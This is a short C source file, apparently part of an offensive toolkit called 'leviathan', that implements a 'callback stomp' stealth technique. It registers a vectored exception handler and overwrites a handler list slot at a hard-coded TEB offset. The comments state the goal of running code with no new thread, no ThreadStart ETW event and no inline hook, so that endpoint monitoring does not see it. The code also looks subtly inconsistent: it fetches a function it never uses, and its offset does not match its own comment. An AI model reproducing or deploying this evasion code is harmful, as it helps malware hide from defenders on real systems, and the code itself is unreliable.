#include "../include/leviathan.h"
/*
 * callback_stomp.c — abuse ntdll!LdrpVectorHandler chain. Register a VEH,
 * then overwrite the registered handler slot itself with our stub.
 * Execution flows through legitimate exception dispatch path — no thread
 * creation, no CreateThread, no ThreadStart ETW event.
 */
void lv_stealth5_callback_stomp(void*target){
 PVOID h=AddVectoredExceptionHandler(1,(PVECTORED_EXCEPTION_HANDLER)target);
 if(!h)return;
 /* overwrite the registered slot's next ptr with our stub — the
  * dispatch walk still sees a "valid" VEH chain but our function is
  * called first. There is no inline hook anywhere. */
 void*(*pNtQueryInformationProcess)(HANDLE,u32,PVOID,ULONG,PULONG)=
  (void*)GetProcAddress(GetModuleHandleA("ntdll.dll"),"NtQueryInformationProcess");
 /* walk VEH list head via TEB->VectorHandlerList for x64 */
 /* (TEB+0x2F58 → VEH list head) */
 void**veh=(void**)__readgsqword(0x30);/* TEB */
 void**list=(void**)((u8*)veh+0x2F58);
 if(list&&list[0]){list[0]=target;}
}
